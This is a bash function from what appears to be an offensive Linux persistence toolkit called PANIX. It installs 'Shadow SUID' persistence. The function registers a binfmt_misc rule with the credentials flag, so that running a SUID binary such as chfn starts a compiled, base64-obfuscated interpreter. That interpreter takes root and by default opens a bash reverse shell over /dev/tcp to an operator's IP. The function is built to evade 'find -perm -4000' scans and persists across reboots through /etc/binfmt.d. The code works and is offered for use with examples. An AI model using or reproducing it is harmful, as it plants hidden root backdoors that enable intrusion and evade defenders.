setup_shadow_suid() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target=""

	# Reference: https://www.sentinelone.com/blog/shadow-suid-for-privilege-persistence-part-1/
	# Reference: https://www.sentinelone.com/blog/shadow-suid-privilege-persistence-part-2/
	# Reference: https://dfir.ch/posts/today_i_learned_binfmt_misc/
	#
	# Shadow SUID abuses the Linux kernel's binfmt_misc mechanism to inherit
	# SUID credentials without the interpreter binary itself having the SUID
	# bit set. This makes the persistence invisible to standard SUID scans
	# such as: find / -perm -4000
	#
	# How it works:
	# 1. A binfmt_misc rule is registered that matches a rarely-used SUID
	#    binary (e.g. chfn) by its first 30 magic bytes.
	# 2. The rule specifies our compiled interpreter and the C (credentials) flag.
	# 3. When anyone executes the target SUID binary, the kernel invokes our
	#    interpreter WITH the SUID privileges of the target binary.
	# 4. Our interpreter runs the payload with root credentials.
	# 5. The interpreter does NOT have the SUID bit — invisible to find -perm.
	#
	# IMPORTANT: The interpreter MUST be a compiled binary (not a script).
	# A bash script interpreter fails because the kernel cannot reliably
	# chain binfmt_misc → shebang → ELF loading for the interpreter.

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_shadow_suid() {
		echo "Usage: ./panix.sh --shadow-suid [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --target <binary>                  Specify SUID binary to target (optional, default: chfn)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --target <binary>                  Specify SUID binary to target (optional, default: chfn)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--target )
				shift
				target="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --shadow-suid --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (with specific target):"
				echo "sudo ./panix.sh --shadow-suid --default --ip 10.10.10.10 --port 1337 --target /usr/bin/chfn"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --shadow-suid --custom --payload 'nohup setsid bash -p -c \"bash -p -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &'"
				exit 0
				;;
			--help|-h )
				usage_shadow_suid
				exit 0
				;;
			* )
				echo "Invalid option for --shadow-suid: $1"
				echo "Try './panix.sh --shadow-suid --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate that exactly one of --default or --custom is provided.
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --shadow-suid --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --shadow-suid --help' for more information."
		exit 1
	fi

	# For --default, require --ip and --port.
	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --shadow-suid --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -p -c 'bash -p -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	# For --custom, require --payload.
	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --shadow-suid --help' for more information."
			exit 1
		fi
	fi

	# ================================================================
	# Step 1: Ensure gcc/cc is available (needed to compile interpreter)
	# ================================================================

	local compiler=""
	if command -v gcc &>/dev/null; then
		compiler="gcc"
	elif command -v cc &>/dev/null; then
		compiler="cc"
	else
		echo "Error: 'gcc' or 'cc' is required to compile the interpreter binary."
		echo "Install with: apt install gcc (Debian/Ubuntu) or yum install gcc (RHEL/CentOS)"
		exit 1
	fi

	echo "[+] Compiler found: $compiler"

	# ================================================================
	# Step 2: Ensure binfmt_misc kernel module is available and mounted
	# ================================================================

	if ! lsmod 2>/dev/null | grep -q binfmt_misc; then
		echo "[*] Loading binfmt_misc kernel module..."
		modprobe binfmt_misc 2>/dev/null
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to load binfmt_misc kernel module."
			echo "Ensure CONFIG_BINFMT_MISC is enabled in your kernel configuration."
			exit 1
		fi
		echo "[+] binfmt_misc kernel module loaded."
	fi

	if ! mount 2>/dev/null | grep -q "binfmt_misc"; then
		echo "[*] Mounting binfmt_misc filesystem..."
		mount -t binfmt_misc none /proc/sys/fs/binfmt_misc 2>/dev/null
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to mount binfmt_misc filesystem."
			exit 1
		fi
		echo "[+] binfmt_misc filesystem mounted."
	fi

	if [[ ! -f /proc/sys/fs/binfmt_misc/register ]]; then
		echo "Error: /proc/sys/fs/binfmt_misc/register not found."
		echo "binfmt_misc may not be properly configured on this system."
		exit 1
	fi

	echo "[+] binfmt_misc is available and mounted."

	# ================================================================
	# Step 3: Find a suitable SUID binary to target
	# ================================================================
	# Default to chfn — a rarely-used legacy command, so hijacking it
	# won't break normal system operation. (Per dfir.ch recommendation)

	local target_binary=""

	if [[ -n "$target" ]]; then
		if [[ ! -f "$target" ]]; then
			echo "Error: Target binary '$target' does not exist."
			exit 1
		fi
		if [[ ! -u "$target" ]]; then
			echo "Error: Target binary '$target' does not have the SUID bit set."
			exit 1
		fi
		target_binary=$(realpath "$target")
	else
		local candidates=(
			"/usr/bin/chfn"
			"/usr/bin/chsh"
			"/usr/bin/newgrp"
			"/usr/bin/gpasswd"
		)

		for candidate in "${candidates[@]}"; do
			if [[ -f "$candidate" && -u "$candidate" ]]; then
				target_binary="$candidate"
				break
			fi
		done

		if [[ -z "$target_binary" ]]; then
			echo "Error: No suitable SUID binary found on the system."
			echo "Checked: ${candidates[*]}"
			echo "Use --target to specify a SUID binary manually."
			exit 1
		fi
	fi

	echo "[*] Target SUID binary: $target_binary"

	# ================================================================
	# Step 4: Remove any existing PANIX binfmt_misc rule
	# ================================================================

	if [[ -f /proc/sys/fs/binfmt_misc/panix ]]; then
		echo "[*] Removing existing PANIX binfmt_misc rule..."
		echo -1 > /proc/sys/fs/binfmt_misc/panix 2>/dev/null
	fi

	# ================================================================
	# Step 5: Extract magic bytes from the target binary
	# ================================================================
	# Extract the first 30 bytes (one line of xxd -p output), matching
	# the approach from dfir.ch. These 30 bytes cover the ELF ident,
	# type, machine, version, and most of the entry point — enough to
	# uniquely identify this specific binary build.

	if ! command -v xxd &>/dev/null; then
		echo "Error: 'xxd' is required but was not found."
		echo "Install with: apt install xxd (Debian/Ubuntu) or yum install vim-common (RHEL/CentOS)"
		exit 1
	fi

	local magic
	magic=$(cat "$target_binary" | xxd -p | head -1 | sed 's/\(..\)/\\x\1/g')

	if [[ -z "$magic" ]]; then
		echo "Error: Failed to extract magic bytes from $target_binary."
		exit 1
	fi

	echo "[*] Extracted magic bytes from target binary."

	# ================================================================
	# Step 6: Compile the interpreter binary
	# ================================================================
	# The interpreter MUST be a compiled ELF binary — NOT a script.
	# A script interpreter fails because binfmt_misc cannot reliably
	# chain through shebang processing.
	#
	# The C binary:
	# 1. setresuid(0,0,0) — lock in root (inherited via binfmt C flag)
	# 2. system(payload)  — run the payload (reverse shell, etc.)
	# 3. return            — exit cleanly

	local interpreter_path="/usr/local/bin/panix-binfmt-interpreter"
	local c_source="/tmp/.panix_interp.c"

	# Base64-encode the payload to safely embed it in C source
	local encoded_payload
	encoded_payload=$(printf '%s' "$payload" | base64 -w0)

	# Write the C source
	cat > "$c_source" <<- 'CEOF'
	// PANIX Shadow SUID binfmt_misc interpreter
	// Reference: https://dfir.ch/posts/today_i_learned_binfmt_misc/
	#define _GNU_SOURCE
	#include <stdlib.h>
	#include <unistd.h>
	int main(void) {
	    setresuid(0, 0, 0);
	    setresgid(0, 0, 0);
	    system("echo PANIX_B64_PAYLOAD | base64 -d | bash");
	    return 0;
	}
	CEOF

	# Replace placeholder with actual base64-encoded payload
	sed -i "s|PANIX_B64_PAYLOAD|${encoded_payload}|" "$c_source"

	# Compile
	"$compiler" -o "$interpreter_path" "$c_source" 2>/dev/null
	if [[ $? -ne 0 ]]; then
		echo "Error: Failed to compile interpreter binary."
		rm -f "$c_source"
		exit 1
	fi

	chmod +x "$interpreter_path"
	rm -f "$c_source"
	echo "[+] Compiled interpreter binary: $interpreter_path"

	# ================================================================
	# Step 7: Register the binfmt_misc rule
	# ================================================================
	# Format: :name:type:offset:magic:mask:interpreter:flags
	# - No offset (:: = default 0)
	# - No mask  (:: = match all magic bytes exactly)
	# - C flag   (inherit SUID credentials from the matched binary)
	#
	# This matches the exact format from dfir.ch:
	#   echo ':name:M::\x7f\x45...::/path/to/interpreter:C' > register

	local reg_string=":panix:M::${magic}::${interpreter_path}:C"

	echo "[*] Registering binfmt_misc rule..."

	echo "$reg_string" > /proc/sys/fs/binfmt_misc/register

	if [[ $? -ne 0 ]]; then
		echo "Error: Failed to register binfmt_misc rule."
		echo ""
		echo "[*] Diagnostic information:"
		echo "[*] Existing binfmt_misc rules:"
		ls /proc/sys/fs/binfmt_misc/ 2>/dev/null | grep -v -E '^(register|status)$'
		echo ""
		echo "[*] Try a different target: sudo ./panix.sh --shadow-suid --default --ip <ip> --port <port> --target /usr/bin/chsh"
		exit 1
	fi

	echo "[+] Registered binfmt_misc rule with C (credentials) flag."

	# Verify registration
	if [[ -f /proc/sys/fs/binfmt_misc/panix ]]; then
		echo "[+] binfmt_misc rule 'panix' is active."
		cat /proc/sys/fs/binfmt_misc/panix
	else
		echo "[-] Warning: binfmt_misc rule 'panix' not found after registration."
	fi

	# ================================================================
	# Step 8: Persist across reboots via systemd-binfmt (/etc/binfmt.d/)
	# ================================================================

	local binfmt_conf=""
	if [[ -d /etc/binfmt.d ]]; then
		binfmt_conf="/etc/binfmt.d/panix.conf"
	elif [[ -d /usr/lib/binfmt.d ]]; then
		binfmt_conf="/usr/lib/binfmt.d/panix.conf"
	fi

	if [[ -n "$binfmt_conf" ]]; then
		printf '%s\n' "$reg_string" > "$binfmt_conf"
		echo "[+] Created persistent binfmt config: $binfmt_conf"
		echo "[*] systemd-binfmt will re-register the rule on next boot."
	else
		echo "[-] Warning: No binfmt.d directory found. Rule will not persist across reboots."
		echo "    Consider adding the registration to /etc/rc.local or a systemd unit."
	fi

	echo ""
	echo "[+] Shadow SUID persistence established!"
	echo "[*] Interpreter does NOT have the SUID bit (invisible to: find / -perm -4000)."
	echo "[*] Persistence triggers when anyone executes: $target_binary"
	echo "[*] The binfmt_misc C flag causes the interpreter to inherit SUID credentials."
}
